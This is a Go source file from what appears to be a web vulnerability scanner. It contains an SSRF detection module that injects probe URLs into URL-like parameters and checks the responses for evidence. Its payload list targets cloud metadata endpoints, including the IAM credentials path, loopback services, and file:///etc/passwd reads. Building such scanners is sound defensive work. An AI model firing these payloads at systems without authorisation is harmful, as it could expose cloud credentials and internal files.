package vuln

import (
	"context"
	"fmt"
	"net/url"
	"regexp"
	"strings"

	"golang.org/x/sync/errgroup"

	"github.com/IloveSinigang666/zerqon/internal/brain"
	"github.com/IloveSinigang666/zerqon/internal/core"
	"github.com/IloveSinigang666/zerqon/internal/detection"
)

// SSRF probes URL-shaped parameters for server-side request patterns:
// cloud metadata endpoints and local services.
type SSRF struct{}

func (SSRF) Name() string       { return "ssrf" }
func (SSRF) MinMode() core.Mode { return core.ModeActive }

var urlParamRe = regexp.MustCompile(`(?i)^(url|uri|path|src|dest|destination|target|redirect|next|return|returnurl|site|link|feed|host|domain|page)$`)

var ssrfProbes = []struct {
	target   string
	evidence []string // substrings proving the fetch happened
	kind     string
}{
	{"http://169.254.169.254/latest/meta-data/", []string{"ami-id", "ami-launch", "instance-id", "iam/security-credentials"}, "ssrf-aws-metadata"},
	// IMDSv2 (audit P3): hardened instances return 401 for plain GETs -
	// that 401 is itself fingerprintable proof the metadata service was
	// reached from the server's network position.
	{"http://169.254.169.254/latest/api/token", []string{"401", "unauthorized"}, "ssrf-aws-imdsv2-present"},
	{"http://100.100.100.200/latest/meta-data/", []string{"region", "instance"}, "ssrf-alibaba-metadata"},
	{"http://metadata.google.internal/computeMetadata/v1/", []string{"metadata-flavor", "instance"}, "ssrf-gcp-metadata"},
	// local services: loopback probes that only succeed if the SERVER
	// fetched them (the scan client cannot reach the target's loopback)
	{"http://127.0.0.1:80/", []string{"<!doctype", "<html", "server:", "index of"}, "ssrf-localhost-80"},
	{"http://127.0.0.1:8080/", []string{"<!doctype", "<html", "server:", "index of"}, "ssrf-localhost-8080"},
	{"http://[::1]/", []string{"<!doctype", "<html", "server:"}, "ssrf-localhost-v6"},
	{"file:///etc/passwd", []string{"root:x:0:0", "root:*:0:0"}, "ssrf-file-read"},
	{"file:///c:/windows/win.ini", []string{"[fonts]", "[extensions]"}, "ssrf-file-read-win"},
}

func (SSRF) Run(ctx context.Context, mc *core.ModuleContext) error {
	var targets []struct{ u, name string }
	// role-aware: the brain's redirect/file roles are exactly the params a
	// server might fetch; the regex remains the fallback when no brain ran
	if b := mc.Shared.Brain(); b != nil {
		for _, ps := range b.Params {
			if ps.Role == core.RoleRedirect || ps.Role == core.RoleFile {
				targets = append(targets, struct{ u, name string }{ps.URL, ps.Name})
			}
		}
		if len(targets) > 0 {
			brain.Reason(mc, "hypothesis", fmt.Sprintf("ssrf: brain selected %d redirect/file-role parameters as server-side fetch candidates", len(targets)))
		}
	}
	if len(targets) == 0 {
		for u, names := range mc.Shared.Params() {
			for _, n := range names {
				if urlParamRe.MatchString(n) {
					targets = append(targets, struct{ u, name string }{u, n})
				}
			}
		}
	}
	// token-like params never carry fetched URLs
	filtered := targets[:0]
	for _, p := range targets {
		if b := mc.Shared.Brain(); b != nil && b.RoleFor(p.u, p.name) == core.RoleToken {
			continue
		}
		filtered = append(filtered, p)
	}
	targets = filtered
	if len(targets) == 0 {
		return nil
	}

	g, gctx := errgroup.WithContext(ctx)
	g.SetLimit(mc.Settings.Concurrency)
	for _, p := range targets {
		p := p
		g.Go(func() error { return ssrfProbe(gctx, mc, p.u, p.name) })
	}
	return g.Wait()
}

func ssrfProbe(ctx context.Context, mc *core.ModuleContext, u, name string) error {
	brain.Reason(mc, "hypothesis", fmt.Sprintf("ssrf: %s %q - probing cloud-metadata and file-scheme fetches (out-of-band module covers blind SSRF separately)", u, name))
	// baseline must NOT include the parameter value the crawl found -
	// otherwise baseline == payload and soft-404 suppression kills the finding.
	baseline, err := mc.FetchScoped(ctx, removeParam(u, name))
	if err != nil {
		return nil
	}
	for _, pr := range ssrfProbes {
		if !mc.CanRequest(ctx) {
			return nil
		}
		probeURL := setParamSSRF(u, name, pr.target)
		resp, err := mc.FetchScoped(ctx, probeURL)
		if err != nil {
			continue
		}
		noteWAF(mc, resp)
		if w := detection.DetectWAF(resp); w != nil && w.Blocked {
			brain.Reason(mc, "suppressed", fmt.Sprintf("ssrf: %s %q - %s probe was blocked by a WAF, not evidence of absence", u, name, pr.kind))
			continue
		}
		hit := ""
		low := strings.ToLower(resp.Body)
		for _, ev := range pr.evidence {
			if strings.Contains(low, ev) {
				hit = ev
				break
			}
		}
		if hit == "" {
			continue
		}
		brain.Reason(mc, "conclusion", fmt.Sprintf("ssrf: %s %q - response contains %q after requesting %s server-side", u, name, hit, pr.target))
		if err := mc.AddFinding(ctx, &core.Candidate{
			Title:    fmt.Sprintf("SSRF - server fetched attacker-controlled URL via %s", name),
			Severity: core.SevCritical,
			Asset:    u, URL: probeURL, Kind: pr.kind + ":" + name,
			Description: fmt.Sprintf("The %s parameter was used server-side: the response contains %q after requesting %s.", name, hit, pr.target),
			Remediation: "Validate outbound URLs server-side against an allowlist; block link-local and file schemes.",
			Prior:       0.85,
			Baseline:    baseline, Payload: resp,
			// v4 W1.2 (H-02): independent baseline re-fetch
			RefetchBaseline: func(rctx context.Context) (*core.Probe, error) {
				return mc.FetchScoped(rctx, removeParam(u, name))
			},
			Resend: func(rctx context.Context) (*core.Probe, error) { return mc.FetchScoped(rctx, probeURL) },
			Reasoning: []string{
				fmt.Sprintf("hypothesis: %s %q is a server-side fetch candidate (role-based targeting)", name, u),
				fmt.Sprintf("observation: after requesting %s the response contains %q - content only the server could have fetched", pr.target, hit),
				"conclusion: the server fetches attacker-controlled URLs - blind SSRF is covered separately by the out-of-band module",
			},
		}); err != nil {
			return err
		}
	}
	return nil
}

func setParamSSRF(rawURL, name, value string) string {
	return setParam(rawURL, name, value) // reuse injection helper
}

// removeParam returns rawURL with `name` stripped from the query.
func removeParam(rawURL, name string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return rawURL
	}
	q := u.Query()
	q.Del(name)
	u.RawQuery = q.Encode()
	return u.String()
}

var _ = fmt.Sprintf
